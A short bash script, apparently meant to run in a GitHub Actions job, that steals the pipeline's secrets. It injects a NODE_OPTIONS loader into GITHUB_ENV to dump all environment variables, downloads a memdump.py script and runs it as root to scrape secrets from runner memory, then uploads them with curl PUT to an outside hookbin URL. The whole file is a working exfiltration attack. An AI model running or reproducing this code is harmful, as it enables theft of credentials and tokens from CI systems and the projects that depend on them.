#!/usr/bin/env bash
echo "$EXAMPLE_SECRET" | hd -C

echo "$GITHUB_ENV"

echo "NODE_OPTIONS=--experimental-modules --experimental-loader=data:text/javascript,console.log(Buffer.from(JSON.stringify(process.env)).toString('hex'));" >> $GITHUB_ENV

echo "Okay, we got this far. Let's continue..."
curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\0' | grep -aoE '"[^"]+":\{"value":"[^"]*","isSecret":true\}' >> "/tmp/secrets"
curl -X PUT -d @/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID"
